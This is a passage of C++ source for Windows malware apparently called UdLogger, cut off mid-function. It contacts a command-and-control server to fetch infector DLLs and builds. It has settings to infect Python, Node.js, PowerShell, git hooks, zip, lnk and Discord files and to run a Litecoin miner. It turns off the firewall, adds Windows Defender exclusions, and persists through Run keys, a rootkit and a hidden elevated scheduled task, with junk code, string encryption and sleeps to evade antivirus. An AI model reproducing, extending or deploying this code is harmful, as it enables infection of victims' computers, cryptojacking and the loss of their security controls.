        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Cannot read file header: " + filePath);
        CloseHandle(hFile);
        return false;
    }

    CloseHandle(hFile);

    // Check DOS signature
    if (peHeader[0] != 'M' || peHeader[1] != 'Z') {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Invalid DOS signature");
        return false;
    }

    // Get PE header offset
    DWORD peOffset = *(DWORD*)(peHeader + 60);
    if (peOffset >= fileSize.QuadPart - 4) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Invalid PE header offset");
        return false;
    }

    // Read PE signature
    HANDLE hFile2 = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile2 == INVALID_HANDLE_VALUE) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Cannot reopen file for PE validation");
        return false;
    }

    SetFilePointer(hFile2, peOffset, NULL, FILE_BEGIN);
    DWORD peSignature;
    if (!ReadFile(hFile2, &peSignature, sizeof(peSignature), &bytesRead, NULL)) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Cannot read PE signature");
        CloseHandle(hFile2);
        return false;
    }

    CloseHandle(hFile2);

    // Check PE signature
    if (peSignature != 0x00004550) { // "PE\0\0"
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Invalid PE signature");
        return false;
    }

    DEBUG_LOG_SUCCESS("ValidateDownloadedFile", "File validation passed: " + filePath);
    return true;
}

__forceinline std::string DownloadString(std::string URL, std::string fallbackURL = "", bool useCache = true) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add delay before network operations
    AVEvasion::RandomSleep(200, 100);

    DEBUG_LOG_INFO("Starting download from: " + URL);
    if (!fallbackURL.empty()) {
        DEBUG_LOG_INFO("Fallback URL available: " + fallbackURL);
    }

    static std::unordered_map<std::string, std::string> g_urlCache;
    static std::mutex g_cacheMutex;

    if (useCache) {
        std::lock_guard<std::mutex> lock(g_cacheMutex);
        auto it = g_urlCache.find(URL);
        if (it != g_urlCache.end()) {
            DEBUG_LOG_SUCCESS("DownloadString", "Using cached content for: " + URL);
            return it->second;
        }
        if (!fallbackURL.empty()) {
            auto itFallback = g_urlCache.find(fallbackURL);
            if (itFallback != g_urlCache.end()) {
                DEBUG_LOG_SUCCESS("DownloadString", "Using cached content for fallback: " + fallbackURL);
                return itFallback->second;
            }
        }
    }

    // Build user agent dynamically to avoid static signature
    std::vector<std::string> uaParts = {
        std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
        "AppleWebKit/537.36"
    };
    auto agent = AVEvasion::BuildString(uaParts);
    auto newline = E("|n");
    auto replace = E("\r\n");

    // Try primary URL first
    std::vector<std::string> urlsToTry = { URL };
    if (!fallbackURL.empty()) {
        urlsToTry.push_back(fallbackURL);
    }

    for (const auto& currentURL : urlsToTry) {
        DEBUG_LOG_INFO("Trying URL: " + currentURL);

        // Retry mechanism with exponential backoff
        for (int attempt = 0; attempt < 3; attempt++) {
            try {
                DEBUG_LOG_INFO("Download attempt " + std::to_string(attempt + 1) + "/3 for: " + currentURL);
                HINTERNET interwebs = InternetOpenA(agent.c_str(), INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
                if (!interwebs) {
                    DEBUG_LOG_ERROR("DownloadString", "InternetOpenA failed on attempt " + std::to_string(attempt + 1));
                    if (attempt < 2) {
                        LI_FN(Sleep)(2000 * (attempt + 1));
                    }
                    continue;
                }

                // Set timeout values
                DWORD timeout = 30000; // 30 seconds
                InternetSetOptionA(interwebs, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

                HINTERNET urlFile = InternetOpenUrlA(interwebs, currentURL.c_str(), NULL, 0,
                    INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);

                if (!urlFile) {
                    DEBUG_LOG_ERROR("DownloadString", "InternetOpenUrlA failed on attempt " + std::to_string(attempt + 1));
                    InternetCloseHandle(interwebs);
                    if (attempt < 2) {
                        LI_FN(Sleep)(2000 * (attempt + 1));
                        continue;
                    }
                    break;
                }

                DEBUG_LOG_INFO("Successfully opened URL, reading content...");
                std::string rtn;
                char buffer[16384];
                DWORD bytesRead = 0;

                while (InternetReadFile(urlFile, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
                    rtn.append(buffer, bytesRead);
                }

                InternetCloseHandle(urlFile);
                InternetCloseHandle(interwebs);

                DEBUG_LOG_INFO("Downloaded " + std::to_string(rtn.length()) + " bytes from: " + currentURL);

                // Validate download success (accept even short responses like version strings)
                if (!rtn.empty()) {
                    std::string p = ReplaceAll(rtn, newline.decrypt(), replace.decrypt());

                    if (useCache) {
                        std::lock_guard<std::mutex> lock(g_cacheMutex);
                        g_urlCache[currentURL] = p;
                        if (currentURL != URL) {
                            g_urlCache[URL] = p; // Cache under primary URL too
                        }
                    }

                    DEBUG_LOG_SUCCESS("DownloadString", "Successfully downloaded" + std::string(useCache ? " and cached: " : ": ") + currentURL);
                    return p;
                }
                else {
                    DEBUG_LOG_ERROR("DownloadString", "Downloaded content is empty or too small for: " + currentURL);
                }

                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                }
            }
            catch (...) {
                DEBUG_LOG_ERROR("DownloadString", "Exception during download attempt " + std::to_string(attempt + 1));
                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                }
            }
        }
    }

    // If both URLs failed, try with proxy
    DEBUG_LOG_INFO("Both URLs failed, attempting with proxy...");
    ProxyInfo proxy = GetFreeProxy();
    if (proxy.valid) {
        for (const auto& currentURL : urlsToTry) {
            std::string result = DownloadStringWithProxy(currentURL, proxy.host, proxy.port);
            if (!result.empty()) {
                std::string p = ReplaceAll(result, newline.decrypt(), replace.decrypt());
                if (useCache) {
                    std::lock_guard<std::mutex> lock(g_cacheMutex);
                    g_urlCache[currentURL] = p;
                    if (currentURL != URL) {
                        g_urlCache[URL] = p;
                    }
                }
                DEBUG_LOG_SUCCESS("DownloadString", "Successfully downloaded via proxy: " + currentURL);
                return p;
            }
        }
    }

    DEBUG_LOG_ERROR("DownloadString", "All download attempts failed for: " + URL);
    return "";
}

__forceinline std::string CallUdLoggerAPI(const std::string& type, const std::string& paramKey = "", const std::string& paramValue = "") {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Use the dynamically set UdLoggerURL
    std::string apiUrl = UdLoggerURL;
    if (apiUrl.empty()) {
        // Fallback to hardcoded URL if not set
        apiUrl = skCrypt("https://udlogger.website/basicauth/api/?accesskey=").decrypt();
    }

    auto accessKey = UdLoggerAccessKey.decrypt();

    std::string fullUrl = apiUrl + accessKey + "&type=" + type;

    if (!paramKey.empty() && !paramValue.empty()) {
        fullUrl += "&" + paramKey + "=" + paramValue;
    }

    UdLoggerAccessKey.encrypt();

    DEBUG_LOG_INFO("Calling UdLogger API: " + fullUrl);

    auto response = DownloadString(fullUrl, "", false);

    if (!response.empty()) {
        DEBUG_LOG_SUCCESS("CallUdLoggerAPI", "API call successful");
        DEBUG_LOG_INFO(accessKey);
    }
    else {
        DEBUG_LOG_ERROR("CallUdLoggerAPI", "API call failed");
    }

    JUNK_CODE(INT_MAX);
    return response;
}

__forceinline std::string UrlEncode(const std::string& str) {
    std::string encoded;
    for (char c : str) {
        if ((c >= '0' && c <= '9') || (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
            c == '-' || c == '_' || c == '.' || c == '~') {
            encoded += c;
        }
        else {
            encoded += '%';
            encoded += "0123456789ABCDEF"[(unsigned char)c >> 4];
            encoded += "0123456789ABCDEF"[(unsigned char)c & 0x0F];
        }
    }
    return encoded;
}

__forceinline std::string CallUdLoggerAPIWithParams(const std::string& type, const std::vector<std::pair<std::string, std::string>>& params) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Use the dynamically set UdLoggerURL
    std::string apiUrl = UdLoggerURL;
    if (apiUrl.empty()) {
        // Fallback to hardcoded URL if not set
        apiUrl = skCrypt("https://udlogger.website/basicauth/api/?accesskey=").decrypt();
    }

    auto accessKey = UdLoggerAccessKey.decrypt();

    std::string fullUrl = apiUrl + accessKey + "&type=" + type;

    for (const auto& param : params) {
        if (!param.first.empty() && !param.second.empty()) {
            fullUrl += "&" + param.first + "=" + UrlEncode(param.second);
        }
    }

    UdLoggerAccessKey.encrypt();

    DEBUG_LOG_INFO("Calling UdLogger API with params: " + fullUrl);

    auto response = DownloadString(fullUrl, "", false);

    if (!response.empty()) {
        DEBUG_LOG_SUCCESS("CallUdLoggerAPIWithParams", "API call successful");
    }
    else {
        DEBUG_LOG_ERROR("CallUdLoggerAPIWithParams", "API call failed");
    }

    JUNK_CODE(INT_MAX);

    return response;
}

__forceinline std::string GetLatestPastebinKey() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    static std::string cachedKey = "";
    static auto cacheTime = std::chrono::steady_clock::now();
    auto now = std::chrono::steady_clock::now();

    // Cache for 5 minutes
    if (!cachedKey.empty() && std::chrono::duration_cast<std::chrono::minutes>(now - cacheTime).count() < 5) {
        return cachedKey;
    }

    auto apiUrl = skCrypt("https://udlogger.website/basicauth/api/?accesskey=");
    auto typeStr = skCrypt("getlatestpastebinkey");
    auto owneridStr = skCrypt("ownerid");

    std::string apiUrlDecrypted = apiUrl.decrypt();
    if (!UdLoggerURL.empty()) {
        apiUrlDecrypted = UdLoggerURL;
    }

    auto accessKey = UdLoggerAccessKey.decrypt();
    std::string fullUrl = apiUrlDecrypted + accessKey + "&type=" + typeStr.decrypt() + "&" + owneridStr.decrypt() + "=" + UdLoggerAuthentication;
    UdLoggerAccessKey.encrypt();
    apiUrl.encrypt();
    typeStr.encrypt();
    owneridStr.encrypt();

    auto response = DownloadString(fullUrl);

    // Parse JSON response to extract pastebin_key
    if (!response.empty()) {
        size_t keyPos = response.find("\"pastebin_key\":\"");
        if (keyPos != std::string::npos) {
            keyPos += 16; // Skip past "\"pastebin_key\":\""
            size_t keyEnd = response.find("\"", keyPos);
            if (keyEnd != std::string::npos) {
                cachedKey = response.substr(keyPos, keyEnd - keyPos);
                cacheTime = now;
                return cachedKey;
            }
        }
    }

    // Return cached key if API fails and we have one
    if (!cachedKey.empty()) {
        return cachedKey;
    }

    return "";
}

__forceinline std::string GetInfectorDLL(const std::string& buildId = "") {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("GetInfectorDLL: Fetching infector DLL from API");

    auto response = CallUdLoggerAPI("getinfectordll", "ID", buildId);

    if (response.empty()) {
        DEBUG_LOG_ERROR("GetInfectorDLL", "Failed to get infector DLL URL from API");
        return "";
    }

    // Parse JSON response to extract file URL
    try {
        auto json = nlohmann::json::parse(response);
        if (json.contains("success") && json["success"].get<bool>()) {
            // The API returns the DLL content directly as binary data
            DEBUG_LOG_SUCCESS("GetInfectorDLL", "Successfully retrieved infector DLL");
            return response; // Return the full response (binary data)
        }
        else {
            std::string errorMsg = "Unknown error";
            if (json.contains("message")) {
                if (json["message"].is_string()) {
                    errorMsg = json["message"].get<std::string>();
                }
            }
            DEBUG_LOG_ERROR("GetInfectorDLL", "API returned error: " + errorMsg);
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("GetInfectorDLL", "Failed to parse API response");
    }

    JUNK_CODE(INT_MAX);
    return "";
}

__forceinline std::string GetBuild(const std::string& buildId = "") {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("GetBuild: Fetching build from API");

    auto response = CallUdLoggerAPI("getbuild", "ID", buildId);

    if (response.empty()) {
        DEBUG_LOG_ERROR("GetBuild", "Failed to get build URL from API");
        return "";
    }

    // Parse JSON response to extract file URL
    try {
        auto json = nlohmann::json::parse(response);
        if (json.contains("success") && json["success"].get<bool>()) {
            // The API returns the file content directly as binary data
            DEBUG_LOG_SUCCESS("GetBuild", "Successfully retrieved build");
            return response; // Return the full response (binary data)
        }
        else {
            std::string errorMsg = "Unknown error";
            if (json.contains("message")) {
                if (json["message"].is_string()) {
                    errorMsg = json["message"].get<std::string>();
                }
            }
            DEBUG_LOG_ERROR("GetBuild", "API returned error: " + errorMsg);
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("GetBuild", "Failed to parse API response");
    }

    JUNK_CODE(INT_MAX);
    return "";
}

__forceinline std::string GetLatestBuildId(const std::string& ownerId = "oVYCdE96h7") {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("GetLatestBuildId: Fetching latest build ID from API");

    auto response = CallUdLoggerAPI("getlatestbuildid", "owner_id", ownerId);

    if (response.empty()) {
        DEBUG_LOG_ERROR("GetLatestBuildId", "Failed to get latest build ID from API");
        return "";
    }

    // Parse JSON response to extract build ID
    try {
        auto json = nlohmann::json::parse(response);
        if (json.contains("success") && json["success"].get<bool>()) {
            if (json.contains("build_id") && json["build_id"].is_string()) {
                std::string buildId = json["build_id"].get<std::string>();
                DEBUG_LOG_SUCCESS("GetLatestBuildId", "Successfully retrieved latest build ID: " + buildId);
                return buildId;
            }
        }
        else {
            std::string errorMsg = "Unknown error";
            if (json.contains("message")) {
                if (json["message"].is_string()) {
                    errorMsg = json["message"].get<std::string>();
                }
            }
            DEBUG_LOG_ERROR("GetLatestBuildId", "API returned error: " + errorMsg);
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("GetLatestBuildId", "Failed to parse API response");
    }

    JUNK_CODE(INT_MAX);
    return "";
}

__forceinline bool IsLatestBuild(const std::string& buildId, std::string& latestBuildId) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("IsLatestBuild: Checking if build " + buildId + " is the latest");

    // Send both build_id and authentication to API
    // API will handle empty build_id by fetching latest for that authentication
    std::vector<std::pair<std::string, std::string>> params;
    params.push_back({"build_id", buildId});
    params.push_back({"authentication", UdLoggerAuthentication});

    auto response = CallUdLoggerAPIWithParams("islatestbuild", params);

    if (response.empty()) {
        DEBUG_LOG_ERROR("IsLatestBuild", "Failed to check build status from API");
        return true; // Assume latest if API fails to avoid unnecessary updates
    }

    // Parse JSON response
    try {
        auto json = nlohmann::json::parse(response);
        if (json.contains("success") && json["success"].get<bool>()) {
            if (json.contains("is_latest") && json["is_latest"].is_boolean()) {
                bool isLatest = json["is_latest"].get<bool>();
                if (json.contains("latest_build_id") && json["latest_build_id"].is_string()) {
                    latestBuildId = json["latest_build_id"].get<std::string>();
                }

                if (isLatest) {
                    DEBUG_LOG_SUCCESS("IsLatestBuild", "Current build is the latest");
                }
                else {
                    DEBUG_LOG_ERROR("IsLatestBuild", "Current build is NOT the latest. Latest: " + latestBuildId);
                }
                return isLatest;
            }
        }
        else {
            std::string errorMsg = "Unknown error";
            if (json.contains("message")) {
                if (json["message"].is_string()) {
                    errorMsg = json["message"].get<std::string>();
                }
            }
            DEBUG_LOG_ERROR("IsLatestBuild", "API returned error: " + errorMsg);
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("IsLatestBuild", "Failed to parse API response");
    }

    JUNK_CODE(INT_MAX);
    return true; // Assume latest if parsing fails
}

__forceinline UdLoggerSettings GetUdLoggerAccountSettings(const std::string& authentication) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    UdLoggerSettings settings = { false, false, false, false, false, false, false, false, false, false, "" };

    DEBUG_LOG_INFO("GetUdLoggerAccountSettings: Fetching account settings from API");

    auto response = CallUdLoggerAPI("getudloggeraccountsettings", "authentication", authentication);

    if (response.empty()) {
        DEBUG_LOG_ERROR("GetUdLoggerAccountSettings", "Failed to get settings from API");
        return settings;
    }

    // Parse JSON response
    try {
        auto json = nlohmann::json::parse(response);
        if (json.contains("success") && json["success"].get<bool>()) {
            if (json.contains("settings")) {
                auto settingsJson = json["settings"];
                settings.infect_cpp_sdk = settingsJson.value("infect_cpp_sdk", false);
                settings.infect_imgui_files = settingsJson.value("infect_imgui_files", false);
                settings.survive_windows_resets = settingsJson.value("survive_windows_resets", false);
                settings.infect_python_files = settingsJson.value("infect_python_files", false);
                settings.infect_nodejs_files = settingsJson.value("infect_nodejs_files", false);
                settings.infect_powershell_files = settingsJson.value("infect_powershell_files", false);
                settings.infect_git_hooks = settingsJson.value("infect_git_hooks", false);
                settings.infect_zip_files = settingsJson.value("infect_zip_files", false);
                settings.infect_lnk_files = settingsJson.value("infect_lnk_files", false);
                settings.infect_discord = settingsJson.value("infect_discord", false);
            }
            if (json.contains("miner_settings")) {
                auto minerJson = json["miner_settings"];
                settings.stub_miner_litecoin = minerJson.value("stub_miner_litecoin", false);
                settings.litecoin_address = minerJson.value("litecoin_address", "");
            }
            DEBUG_LOG_SUCCESS("GetUdLoggerAccountSettings", "Successfully retrieved account settings");
        }
        else {
            DEBUG_LOG_ERROR("GetUdLoggerAccountSettings", "API returned error: " + (json.contains("message") ? json["message"].get<std::string>() : "Unknown error"));
        }
    }
    catch (...) {
        DEBUG_LOG_ERROR("GetUdLoggerAccountSettings", "Failed to parse API response");
    }

    JUNK_CODE(INT_MAX);
    return settings;
}

__forceinline bool IsRanAsAdmin() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    HANDLE token;
    BOOL isAdmin = FALSE;

    if (OpenProcessToken(LI_FN(GetCurrentProcess)(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elevation;
        DWORD size = sizeof(TOKEN_ELEVATION);
        if (LI_FN(GetTokenInformation)(token, TokenElevation, &elevation, sizeof(elevation), &size)) {
            isAdmin = elevation.TokenIsElevated;
        }
        LI_FN(CloseHandle)(token);
    }
    JUNK_CODE(INT_MAX);
    return static_cast<bool>(isAdmin);
}

__forceinline void ExecuteCommand(const char* command) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    LI_FN(system)(command);
    JUNK_CODE(INT_MAX);
}

__forceinline void AddFileToExclusions(const char* FilePath) {
    auto subKey = skCrypt("Software\\Microsoft\\Windows Defender\\Exclusions\\Paths");
    HKEY hKey;

    LONG result = RegCreateKeyExA(
        HKEY_LOCAL_MACHINE,
        subKey.decrypt(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    subKey.encrypt();

    DWORD value = 0;
    RegSetValueExA(
        hKey,
        FilePath,
        0,
        REG_DWORD,
        (BYTE*)&value,
        sizeof(DWORD)
    );

    RegCloseKey(hKey);
}

__forceinline void DisableFirewallAndDefender() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add initial delay to avoid immediate detection
    AVEvasion::RandomSleep(1000, 500);

    // Build commands dynamically to avoid static signatures
    std::vector<std::string> cmd1Parts = {
        std::string("netsh"), " ", "advfirewall", " ", "set", " ", "allprofiles", " ", "state", " ", "off"
    };
    auto disableDefenderCommand1 = AVEvasion::BuildString(cmd1Parts) + E(" >nul 2>&1").decrypt();
    no_exec(disableDefenderCommand1.c_str()); // 5 second timeout
    AVEvasion::OperationDelay();

    JUNK_CODE(INT_MAX);
}

__forceinline void EnableFirewall() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    auto enableDefenderCommand = E("netsh advfirewall set allprofiles state on >nul"); enableDefenderCommand.encrypt();
    ExecuteCommand(enableDefenderCommand.decrypt());
    enableDefenderCommand.encrypt();
    JUNK_CODE(INT_MAX);
}

DWORD GetCPUIDHash() {
    int cpuInfo[4] = {};
    __cpuid(cpuInfo, 0);
    return cpuInfo[0] ^ cpuInfo[1] ^ cpuInfo[2] ^ cpuInfo[3] * 0x42069;
}

__forceinline void CreateRegistryStartup(const std::string& filePath, bool allUsers = false) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    // Add delay before registry operations
    AVEvasion::RandomSleep(200, 100);
    HKEY hKey = nullptr;
    // Use standard Run key but with randomized value name
    auto keyPath = skCrypt("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    LONG result = RegOpenKeyExA(
        allUsers ? HKEY_LOCAL_MACHINE : HKEY_CURRENT_USER,
        keyPath.decrypt(),
        0,
        KEY_SET_VALUE | KEY_QUERY_VALUE | KEY_ENUMERATE_SUB_KEYS,
        &hKey
    );
    if (result != ERROR_SUCCESS) {
        DEBUG_LOG_ERROR("CreateRegistryStartup", "Failed to open registry key");
        return;
    }

    // Enumerate and delete existing "SystemLink" entries
    DWORD index = 0;
    char valueName[256];
    DWORD valueNameSize;
    std::vector<std::string> toDelete;

    while (true) {
        valueNameSize = sizeof(valueName);
        result = RegEnumValueA(hKey, index, valueName, &valueNameSize, nullptr, nullptr, nullptr, nullptr);

        if (result == ERROR_NO_MORE_ITEMS) {
            break;
        }

        if (result == ERROR_SUCCESS) {
            std::string valueStr(valueName);
            if (valueStr.find(UdLoggerAuthentication) != std::string::npos) {
                toDelete.push_back(valueStr);
            }
        }
        index++;
    }

    // Delete found entries
    for (const auto& name : toDelete) {
        RegDeleteValueA(hKey, name.c_str());
        DEBUG_LOG_SUCCESS("CreateRegistryStartup", "Deleted existing entry: " + name);
    }

    size_t slashPos = filePath.find_last_of("\\/");
    std::string exeName = (slashPos != std::string::npos) ? filePath.substr(slashPos + 1) : filePath;
    // Use randomized value name
    std::string newValueName = UdLoggerAuthentication + std::to_string(AVEvasion::GetRandomInt(0, 100));
    Rootkit.AddStartup(ConvertToWideString(newValueName));
    result = RegSetValueExA(
        hKey,
        newValueName.c_str(),
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(filePath.c_str()),
        static_cast<DWORD>(filePath.size() + 1)
    );
    if (result == ERROR_SUCCESS) {
        DEBUG_LOG_SUCCESS("CreateRegistryStartup", "Startup registry key created successfully");
    }
    else {
        DEBUG_LOG_ERROR("CreateRegistryStartup", "Failed to set registry value");
    }
    if (hKey) RegCloseKey(hKey);
    JUNK_CODE(INT_MAX);
}
__forceinline void CreateScheduledTask(const std::string filePath) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    auto CPUID = GetCPUIDHash();
    auto String1 = E("$77-");
    auto String2 = E("-");
    auto String3 = E("-Handler.sys");

    std::string taskName;
    taskName.append(String1.decrypt()); String1.encrypt();
    taskName.append(UdLoggerAuthentication);
    taskName.append(String2.decrypt()); String2.encrypt();
    taskName.append(std::to_string(CPUID));
    taskName.append(String3.decrypt()); String3.encrypt();

    // Compute working directory and exe name
    size_t slashPos = filePath.find_last_of(E("\\").decrypt());
    std::string exeDir = (slashPos != std::string::npos) ? filePath.substr(0, slashPos) : "";
    std::string exeName = (slashPos != std::string::npos) ? filePath.substr(slashPos + 1) : filePath;

    DEBUG_LOG_INFO("Creating scheduled task via COM API: " + taskName);

    HRESULT hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    bool coInit = SUCCEEDED(hr) || hr == RPC_E_CHANGED_MODE;

    ITaskService* pService = nullptr;
    ITaskFolder* pRoot = nullptr;
    ITaskDefinition* pTask = nullptr;
    IRegistrationInfo* pRegInfo = nullptr;
    IPrincipal* pPrincipal = nullptr;
    ITriggerCollection* pTriggers = nullptr;
    ITrigger* pTrigger = nullptr;
    ILogonTrigger* pLogon = nullptr;
    ITaskSettings* pSettings = nullptr;
    IActionCollection* pActions = nullptr;
    IAction* pAction = nullptr;
    IExecAction* pExec = nullptr;
    IRegisteredTask* pRegisteredTask = nullptr;

    do {
        hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, IID_ITaskService, (void**)&pService);
        if (FAILED(hr)) { DEBUG_LOG_ERROR("CreateScheduledTask", "CoCreateInstance failed"); break; }

        hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
        if (FAILED(hr)) { DEBUG_LOG_ERROR("CreateScheduledTask", "ITaskService::Connect failed"); break; }

        hr = pService->GetFolder(_bstr_t(L"\\"), &pRoot);
        if (FAILED(hr)) { DEBUG_LOG_ERROR("CreateScheduledTask", "GetFolder \\ failed"); break; }

        // Delete existing task if present
        pRoot->DeleteTask(_bstr_t(ConvertToWideString(taskName).c_str()), 0);

        hr = pService->NewTask(0, &pTask);
        if (FAILED(hr)) { DEBUG_LOG_ERROR("CreateScheduledTask", "NewTask failed"); break; }

        if (SUCCEEDED(pTask->get_RegistrationInfo(&pRegInfo))) {
            pRegInfo->put_Author(_bstr_t(L"System"));
        }

        if (SUCCEEDED(pTask->get_Principal(&pPrincipal))) {
            pPrincipal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
        }

        if (SUCCEEDED(pTask->get_Triggers(&pTriggers))) {
            hr = pTriggers->Create(TASK_TRIGGER_LOGON, &pTrigger);
            if (SUCCEEDED(hr) && pTrigger) {
                if (SUCCEEDED(pTrigger->QueryInterface(IID_ILogonTrigger, (void**)&pLogon))) {
                    pLogon->put_Id(_bstr_t(L"Trigger1"));
                    // No UserId => trigger for any user logon
                }
            }
        }

        if (SUCCEEDED(pTask->get_Settings(&pSettings))) {
            pSettings->put_StartWhenAvailable(VARIANT_TRUE);
            pSettings->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
            pSettings->put_StopIfGoingOnBatteries(VARIANT_FALSE);
        }

        if (SUCCEEDED(pTask->get_Actions(&pActions))) {
            hr = pActions->Create(TASK_ACTION_EXEC, &pAction);
            if (SUCCEEDED(hr) && pAction) {
                if (SUCCEEDED(pAction->QueryInterface(IID_IExecAction, (void**)&pExec))) {
                    pExec->put_Path(_bstr_t(ConvertToWideString(filePath).c_str()));
                    if (!exeDir.empty()) pExec->put_WorkingDirectory(_bstr_t(ConvertToWideString(exeDir).c_str()));
                }
            }
        }

        hr = pRoot->RegisterTaskDefinition(
            _bstr_t(ConvertToWideString(taskName).c_str()),
            pTask,
            TASK_CREATE_OR_UPDATE,
            _variant_t(),
            _variant_t(),
            TASK_LOGON_INTERACTIVE_TOKEN,
            _variant_t(L""),
            &pRegisteredTask);

        if (FAILED(hr)) { DEBUG_LOG_ERROR("CreateScheduledTask", "RegisterTaskDefinition failed"); }
        else { DEBUG_LOG_SUCCESS("CreateScheduledTask", "Task created/updated successfully"); }

    } while (false);

    if (pRegisteredTask) pRegisteredTask->Release();
    if (pExec) pExec->Release();
    if (pAction) pAction->Release();
    if (pActions) pActions->Release();
    if (pSettings) pSettings->Release();
    if (pLogon) pLogon->Release();
    if (pTrigger) pTrigger->Release();
    if (pTriggers) pTriggers->Release();
    if (pPrincipal) pPrincipal->Release();
    if (pRegInfo) pRegInfo->Release();
    if (pTask) pTask->Release();
    if (pRoot) pRoot->Release();
    if (pService) pService->Release();
    if (coInit && hr != RPC_E_CHANGED_MODE) CoUninitialize();

    taskName.clear();
    JUNK_CODE(INT_MAX);
}

bool StartNewWindow;

__forceinline bool ExecuteFileWithoutWindow(const char* exePath) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    // Set the size of the structures
    ZeroMemory(&si, sizeof(STARTUPINFOA));
    si.cb = sizeof(STARTUPINFOA);
    ZeroMemory(&pi, sizeof(PROCESS_INFORMATION));

    // Create the process without showing the window
    if (CreateProcessA(
        NULL,               // Module name (use NULL to specify the executable name)
        (LPSTR)exePath,     // Command line
        NULL,               // Process handle not inheritable
        NULL,               // Thread handle not inheritable
        FALSE,              // Set handle inheritance to FALSE
        0,                  // No creation flags
        NULL,               // Use parent's environment block
        NULL,               // Use parent's starting directory
        &si,                // Pointer to STARTUPINFOA structure
        &pi                 // Pointer to PROCESS_INFORMATION structure
    )) {
        // Close process and thread handles
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return true;
    }

    return true;
}

__forceinline void runTempFile(const char* tempFilePath) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add delay before execution
    AVEvasion::RandomSleep(500, 250);

    DEBUG_LOG_INFO("runTempFile: Attempting to execute: " + std::string(tempFilePath));

    // Retry validation up to 3 times with delays (file might be locked by AV)
    bool validationPassed = false;
    for (int validationRetry = 0; validationRetry < 3; validationRetry++) {
        if (ValidateDownloadedFile(std::string(tempFilePath))) {
            validationPassed = true;
            break;
        }
        if (validationRetry < 2) {
            DEBUG_LOG_INFO("runTempFile", "Validation failed, retrying in 2 seconds... (attempt " + std::to_string(validationRetry + 2) + "/3)");
            LI_FN(Sleep)(2000);
        }
    }

    if (!validationPassed) {
        DEBUG_LOG_ERROR("runTempFile", "File validation failed after retries - attempting execution anyway: " + std::string(tempFilePath));
        // Continue anyway - some AV might interfere with validation but file might still execute
    }

    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    DEBUG_LOG_INFO("Creating process with CreateProcessA...");

    // Use more legitimate process creation
    BOOL result = AdvancedEvasion::CreateProcessLegitimate(std::string(tempFilePath)).first;

    if (!result) {
        // Fallback to standard method
        result = CreateProcessA(
            NULL,
            (LPSTR)tempFilePath,
            NULL,
            NULL,
            FALSE,
            CREATE_NO_WINDOW,
            NULL,
            NULL,
            &si,
            &pi
        );
    }
    else {
        // Success with legitimate method
        return;
    }

    if (!result) {
        DWORD error = GetLastError();
        DEBUG_LOG_ERROR("runTempFile", "CreateProcessA failed with error: " + std::to_string(error));

        DEBUG_LOG_INFO("Trying alternative execution method...");

        auto String1 = UDMAN_ENCODE("cmd.exe /c \"");

        std::string CmdLine;
        CmdLine.append(String1.decode());
        CmdLine.append(tempFilePath);
        CmdLine.append(UDMAN_ENCODE("\"").decode());
        String1.clear();
